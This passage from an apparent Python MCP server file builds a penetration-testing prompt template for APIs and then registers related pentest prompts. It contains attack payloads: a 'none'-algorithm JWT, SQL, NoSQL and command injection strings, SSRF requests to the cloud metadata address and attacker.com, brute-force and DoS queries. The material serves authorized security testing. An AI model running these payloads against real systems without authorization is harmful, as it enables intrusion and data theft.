ffuf_fuzz(target="https://{domain}/FUZZ/{base_path}", wordlist="common",
          filter_code="404")
```

### Common Documentation Paths
```
gobuster_scan(target="https://{domain}", mode="dir", wordlist="common",
              extensions="json,yaml,yml")
```

**Look for:**
- `/swagger-ui.html`, `/swagger-ui/`
- `/api/docs`, `/api/v1/docs`
- `/graphql/playground`, `/graphiql`
- `/.well-known/`
- `/health`, `/status`, `/metrics`

---

## 1.2 Endpoint Enumeration

### Directory Fuzzing
```
# REST API endpoint discovery
ffuf_fuzz(target="{target}/FUZZ", wordlist="common",
          filter_code="404", threads=50)

# Version enumeration
ffuf_fuzz(target="https://{domain}/api/vFUZZ/{base_path}",
          wordlist="common", filter_code="404")

# Parameter discovery
arjun_discover(target="{target}", method="GET", threads=10)
arjun_discover(target="{target}", method="POST", threads=10)
```

### HTTP Method Enumeration
```
# Test all HTTP methods on discovered endpoints
curl_request(url="{target}/users", method="OPTIONS")
curl_request(url="{target}/users", method="GET")
curl_request(url="{target}/users", method="POST")
curl_request(url="{target}/users", method="PUT")
curl_request(url="{target}/users", method="PATCH")
curl_request(url="{target}/users", method="DELETE")
curl_request(url="{target}/users", method="HEAD")
curl_request(url="{target}/users", method="TRACE")
```

---

## 1.3 Technology Fingerprinting

```
# Identify backend technologies
whatweb_scan(target="{target}", aggression=3)

# HTTP probe for tech detection
httpx_probe(targets="{domain}", ports="80,443,8080,8443,3000,5000")

# Check response headers
curl_request(url="{target}", method="HEAD", show_headers=True)
```

**Record:**
- [ ] Web server (nginx, Apache, IIS)
- [ ] Programming language/framework
- [ ] API gateway (Kong, AWS API Gateway, etc.)
- [ ] WAF presence

---

# PHASE 2: AUTHENTICATION TESTING

## 2.1 Authentication Mechanism Analysis

{"### JWT Token Testing" if auth_method in ['jwt', 'unknown'] else ""}
{"" if auth_method not in ['jwt', 'unknown'] else '''
```
# Test JWT vulnerabilities
# 1. Decode token (don't need key for this)
# Use jwt.io or jwt_tool

# 2. Test "none" algorithm
curl_request(url="''' + target + '''/protected",
             headers="Authorization:Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwicm9sZSI6ImFkbWluIn0.",
             method="GET")

# 3. Test algorithm confusion (RS256 -> HS256)
# 4. Check token expiration handling
# 5. Test signature verification bypass
```

**JWT Checks:**
- [ ] Algorithm "none" accepted
- [ ] Algorithm confusion possible
- [ ] Weak secret key (brute-forceable)
- [ ] Missing expiration (exp claim)
- [ ] Sensitive data in payload
- [ ] Token not invalidated on logout
'''}

{"### OAuth 2.0 Testing" if auth_method in ['oauth', 'unknown'] else ""}
{"" if auth_method not in ['oauth', 'unknown'] else '''
```
# OAuth endpoint discovery
curl_request(url="https://''' + domain + '''/.well-known/oauth-authorization-server", method="GET")
curl_request(url="https://''' + domain + '''/.well-known/openid-configuration", method="GET")

# Test redirect_uri validation
# Test state parameter validation
# Test PKCE implementation
```

**OAuth Checks:**
- [ ] Open redirect in redirect_uri
- [ ] Missing/weak state parameter
- [ ] Authorization code reuse
- [ ] Token leakage in URL
- [ ] Scope escalation possible
'''}

{"### API Key Testing" if auth_method in ['api_key', 'unknown'] else ""}
{"" if auth_method not in ['api_key', 'unknown'] else '''
```
# Test API key in different locations
curl_request(url="''' + target + '''", method="GET",
             headers="X-API-Key:test_key")
curl_request(url="''' + target + '''", method="GET",
             headers="Authorization:ApiKey test_key")
curl_request(url="''' + target + '''?api_key=test_key", method="GET")
```

**API Key Checks:**
- [ ] Key transmitted in URL (logged in access logs)
- [ ] Key not rotated regularly
- [ ] Overly permissive key scope
- [ ] Key enumeration possible
'''}

---

## 2.2 Authentication Bypass Testing

```
# Test without authentication
curl_request(url="{target}/users", method="GET")
curl_request(url="{target}/admin", method="GET")

# Test with empty/null authentication
curl_request(url="{target}/users", method="GET",
             headers="Authorization:")
curl_request(url="{target}/users", method="GET",
             headers="Authorization:Bearer")
curl_request(url="{target}/users", method="GET",
             headers="Authorization:Bearer null")

# Test with manipulated headers
curl_request(url="{target}/users", method="GET",
             headers="X-Original-URL:/admin")
curl_request(url="{target}/users", method="GET",
             headers="X-Forwarded-For:127.0.0.1")
```

---

## 2.3 Brute Force & Credential Testing

```
# Test rate limiting first!
# If no rate limiting, proceed with caution

# Login endpoint testing
ffuf_fuzz(target="{target}/auth/login", method="POST",
          data='{{"username":"admin","password":"FUZZ"}}',
          wordlist="small", threads=1,
          headers="Content-Type:application/json",
          filter_code="401,403")
```

⚠️ **Always test rate limiting before brute force attempts!**

---

# PHASE 3: AUTHORIZATION TESTING (OWASP API1 & API5)

## 3.1 Broken Object Level Authorization (BOLA/IDOR)

```
# Test horizontal privilege escalation
# Replace user IDs in endpoints

curl_request(url="{target}/users/1", method="GET")
curl_request(url="{target}/users/2", method="GET")
curl_request(url="{target}/users/100", method="GET")
curl_request(url="{target}/users/999999", method="GET")

# Test with different ID formats
curl_request(url="{target}/users/00000001", method="GET")
curl_request(url="{target}/users/1%00", method="GET")

# Test UUID guessing
curl_request(url="{target}/users/00000000-0000-0000-0000-000000000001", method="GET")

# Test resource access via different parameters
curl_request(url="{target}/orders?user_id=1", method="GET")
curl_request(url="{target}/orders?user_id=2", method="GET")
```

**BOLA Checklist:**
- [ ] Can access other users' data via ID manipulation
- [ ] Can modify other users' resources
- [ ] Can delete other users' resources
- [ ] Sequential IDs expose enumeration risk

---

## 3.2 Broken Function Level Authorization (BFLA)

```
# Test admin endpoints with regular user token
curl_request(url="{target}/admin/users", method="GET")
curl_request(url="{target}/admin/config", method="GET")
curl_request(url="{target}/internal/metrics", method="GET")
curl_request(url="{target}/debug", method="GET")

# Test privilege escalation via method change
curl_request(url="{target}/users/1", method="GET")   # Allowed
curl_request(url="{target}/users/1", method="PUT")   # Should be denied
curl_request(url="{target}/users/1", method="DELETE") # Should be denied

# Test role manipulation
curl_request(url="{target}/users/1", method="PATCH",
             data='{{"role":"admin"}}',
             headers="Content-Type:application/json")
```

**BFLA Checklist:**
- [ ] Admin endpoints accessible by regular users
- [ ] HTTP method restrictions enforced
- [ ] Role-based access properly implemented

---

## 3.3 Broken Object Property Level Authorization (BOPLA)

```
# Test mass assignment
curl_request(url="{target}/users", method="POST",
             data='{{"name":"test","email":"test@test.com","role":"admin","is_admin":true,"verified":true}}',
             headers="Content-Type:application/json")

# Test excessive data exposure
curl_request(url="{target}/users/me", method="GET")
# Check if response includes: password_hash, SSN, credit_card, etc.

# Test field-level access
curl_request(url="{target}/users/1?fields=password,credit_card", method="GET")
```

---

# PHASE 4: INJECTION TESTING (OWASP API3 & API8)

## 4.1 SQL Injection

```
# Automated SQLi testing
sqlmap_scan(target_url="{target}/users?id=1", level=3, risk=2)
sqlmap_scan(target_url="{target}/search?q=test", level=3, risk=2)

# Manual tests
curl_request(url="{target}/users?id=1'", method="GET")
curl_request(url="{target}/users?id=1 OR 1=1", method="GET")
curl_request(url="{target}/users?id=1; DROP TABLE users--", method="GET")
```

## 4.2 NoSQL Injection

```
# MongoDB injection
curl_request(url="{target}/users", method="POST",
             data='{{"username":{{"$gt":""}},"password":{{"$gt":""}}}}',
             headers="Content-Type:application/json")

curl_request(url="{target}/users?username[$ne]=admin", method="GET")
```

## 4.3 Command Injection

```
# Test command injection in parameters
curl_request(url="{target}/convert?file=test.pdf;id", method="GET")
curl_request(url="{target}/ping?host=127.0.0.1|id", method="GET")
```

## 4.4 Server-Side Request Forgery (SSRF)

```
# Test SSRF vulnerabilities
nuclei_scan(target="{target}", tags="ssrf")

# Manual SSRF tests
curl_request(url="{target}/fetch?url=http://127.0.0.1:80", method="GET")
curl_request(url="{target}/fetch?url=http://169.254.169.254/latest/meta-data/", method="GET")
curl_request(url="{target}/webhook?callback=http://attacker.com", method="POST")
```

---

# PHASE 5: {api_type.upper()}-SPECIFIC TESTING

{"## GraphQL Security Testing" if api_type == "GraphQL" else "## REST API Security Testing"}

{'''
### 5.1 GraphQL Introspection
```
# Full schema introspection
curl_request(url="''' + target + '''/graphql", method="POST",
             data='{"query":"{ __schema { queryType { name } mutationType { name } types { name kind fields { name type { name kind } } } } }"}',
             headers="Content-Type:application/json")
```

### 5.2 GraphQL Batching Attacks
```
# Batch query attack (bypass rate limiting)
curl_request(url="''' + target + '''/graphql", method="POST",
             data='[{"query":"{ user(id:1) { email } }"},{"query":"{ user(id:2) { email } }"},{"query":"{ user(id:3) { email } }"}]',
             headers="Content-Type:application/json")
```

### 5.3 GraphQL Depth/Complexity Attacks
```
# Nested query attack (DoS)
curl_request(url="''' + target + '''/graphql", method="POST",
             data='{"query":"{ users { friends { friends { friends { friends { name } } } } } }"}',
             headers="Content-Type:application/json")
```

### 5.4 GraphQL Field Suggestions
```
# Use typos to discover fields
curl_request(url="''' + target + '''/graphql", method="POST",
             data='{"query":"{ usr { name } }"}',
             headers="Content-Type:application/json")
```

**GraphQL Checklist:**
- [ ] Introspection enabled in production
- [ ] No query depth limits
- [ ] No query complexity limits
- [ ] Batching allows rate limit bypass
- [ ] Field suggestions leak schema info
''' if api_type == "GraphQL" else '''
### 5.1 REST API Versioning
```
# Test version-specific vulnerabilities
curl_request(url="https://''' + domain + '''/api/v1/users", method="GET")
curl_request(url="https://''' + domain + '''/api/v2/users", method="GET")
curl_request(url="https://''' + domain + '''/api/v0/users", method="GET")  # Old version?
```

### 5.2 Content-Type Manipulation
```
# Test different content types
curl_request(url="''' + target + '''/users", method="POST",
             data='{"name":"test"}',
             headers="Content-Type:application/json")

curl_request(url="''' + target + '''/users", method="POST",
             data='<user><name>test</name></user>',
             headers="Content-Type:application/xml")

curl_request(url="''' + target + '''/users", method="POST",
             data='name=test',
             headers="Content-Type:application/x-www-form-urlencoded")
```

### 5.3 HTTP Parameter Pollution
```
curl_request(url="''' + target + '''/users?id=1&id=2", method="GET")
curl_request(url="''' + target + '''/transfer?amount=100&amount=1", method="POST")
```

### 5.4 REST API Filtering Bypass
```
# Test filter parameter injection
curl_request(url="''' + target + '''/users?filter=role:admin", method="GET")
curl_request(url="''' + target + '''/users?sort=password", method="GET")
curl_request(url="''' + target + '''/users?include=password", method="GET")
```

**REST API Checklist:**
- [ ] Old API versions still accessible
- [ ] XML parser vulnerable to XXE
- [ ] HPP affects business logic
- [ ] Filtering exposes sensitive fields
'''}

---

# PHASE 6: RATE LIMITING & RESOURCE CONSUMPTION (OWASP API4)

## 6.1 Rate Limiting Tests

```
# Test rate limiting (start slow!)
# Monitor for 429 Too Many Requests

# Sequential requests
for i in {{1..100}}; do
  curl_request(url="{target}/users", method="GET")
done

# Check if rate limiting applies to:
# - Different endpoints
# - Different HTTP methods
# - Authenticated vs unauthenticated
# - Different user accounts
```

## 6.2 Resource Exhaustion

```
# Large payload test
curl_request(url="{target}/upload", method="POST",
             data="<large_file_here>")

# Pagination abuse
curl_request(url="{target}/users?limit=1000000", method="GET")
curl_request(url="{target}/users?page_size=999999", method="GET")

# Search complexity
curl_request(url="{target}/search?q=a*****************************", method="GET")
```

---

# PHASE 7: BUSINESS LOGIC TESTING

## 7.1 Business Flow Bypass

```
# Skip steps in multi-step processes
# Example: Skip payment in checkout

curl_request(url="{target}/cart/checkout", method="POST")  # Skip cart add
curl_request(url="{target}/order/confirm", method="POST")  # Skip payment

# Race conditions
# Send concurrent requests to exploit timing issues
```

## 7.2 Price/Quantity Manipulation

```
# Test negative values
curl_request(url="{target}/cart/add", method="POST",
             data='{{"product_id":1,"quantity":-1,"price":-100}}',
             headers="Content-Type:application/json")

# Test zero values
curl_request(url="{target}/transfer", method="POST",
             data='{{"amount":0,"to_account":"attacker"}}',
             headers="Content-Type:application/json")

# Test decimal manipulation
curl_request(url="{target}/transfer", method="POST",
             data='{{"amount":0.001}}',
             headers="Content-Type:application/json")
```

---

# PHASE 8: DATA EXPOSURE TESTING

## 8.1 Sensitive Data in Responses

```
# Check for excessive data exposure
curl_request(url="{target}/users/me", method="GET")

# Look for in responses:
# - Password hashes
# - API keys/tokens
# - PII (SSN, credit cards)
# - Internal IDs
# - Debug information
```

## 8.2 Error Message Analysis

```
# Trigger errors and analyze responses
curl_request(url="{target}/users/invalid", method="GET")
curl_request(url="{target}/users/-1", method="GET")
curl_request(url="{target}/users/{{{{test}}}}", method="GET")

# Check for:
# - Stack traces
# - Database errors
# - Internal paths
# - Version information
```

---

# PHASE 9: SECURITY HEADERS & CONFIGURATION

## 9.1 Security Headers Check

```
curl_request(url="{target}", method="HEAD", show_headers=True)
```

**Required Headers:**
- [ ] `Strict-Transport-Security` (HSTS)
- [ ] `X-Content-Type-Options: nosniff`
- [ ] `X-Frame-Options: DENY`
- [ ] `Content-Security-Policy`
- [ ] `Cache-Control: no-store` (for sensitive data)

**CORS Configuration:**
- [ ] `Access-Control-Allow-Origin` not `*`
- [ ] `Access-Control-Allow-Credentials` properly set
- [ ] `Access-Control-Allow-Methods` restricted

---

# PHASE 10: AUTOMATED VULNERABILITY SCANNING

```
# Nuclei API-specific templates
nuclei_scan(target="{target}", tags="api,token,exposure", severity="medium,high,critical")

# General vulnerability scan
nikto_scan(target="{target}")

# Exploit database search
searchsploit_search(search_term="api <technology>")
```

---

# 📋 OWASP API TOP 10 (2023) CHECKLIST

| # | Vulnerability | Status | Severity |
|---|--------------|--------|----------|
| API1 | Broken Object Level Authorization | ⬜ | |
| API2 | Broken Authentication | ⬜ | |
| API3 | Broken Object Property Level Authorization | ⬜ | |
| API4 | Unrestricted Resource Consumption | ⬜ | |
| API5 | Broken Function Level Authorization | ⬜ | |
| API6 | Unrestricted Access to Sensitive Business Flows | ⬜ | |
| API7 | Server Side Request Forgery | ⬜ | |
| API8 | Security Misconfiguration | ⬜ | |
| API9 | Improper Inventory Management | ⬜ | |
| API10 | Unsafe Consumption of APIs | ⬜ | |

---

# 📝 REPORTING TEMPLATE

## Executive Summary
[Brief overview of API security posture]

## Critical Findings
1. [Finding] - [CVSS Score] - [Affected Endpoint]

## Methodology
- Testing performed against: {target}
- API Type: {api_type}
- Authentication Method: {auth_method}
- Testing Date: [DATE]

## Detailed Findings
### Finding 1: [Title]
- **Severity:** Critical/High/Medium/Low
- **CVSS Score:** X.X
- **Affected Endpoint:** {target}/endpoint
- **Description:** [What was found]
- **Impact:** [Business impact]
- **Proof of Concept:** [Steps to reproduce]
- **Remediation:** [How to fix]

---

## ⚡ QUICK COMMAND REFERENCE

```python
# Full API reconnaissance
whatweb_scan("{target}")
httpx_probe("{domain}")
gobuster_scan("{target}", mode="dir", extensions="json")
arjun_discover("{target}", method="GET")
arjun_discover("{target}", method="POST")

# Vulnerability scanning
nuclei_scan("{target}", tags="api")
sqlmap_scan("{target}?id=1", level=2, risk=2)

# Authentication testing
ffuf_fuzz("{target}/auth/login", method="POST", wordlist="common")
```

---

**⚠️ Remember:**
1. Stay within authorized scope
2. Document all findings with evidence
3. Report critical findings immediately
4. Do not access/exfiltrate real user data
5. Clean up any test data created
"""

    return api_security_full


# =============================================================================
# REGISTER ALL PROMPTS
# =============================================================================

def register_all_prompts():
    """Register all pentest prompts with the MCP server."""
    _register_web_pentest_full()
    _register_quick_recon()
    _register_api_pentest()
    _register_api_security_full()  # New comprehensive API testing
    _register_network_pentest()
    _register_wordpress_pentest()
    _register_vuln_assessment()
    _register_owasp_top10()
    _register_passive_recon()
    _register_list_skills()


# Auto-register when imported
register_all_prompts()
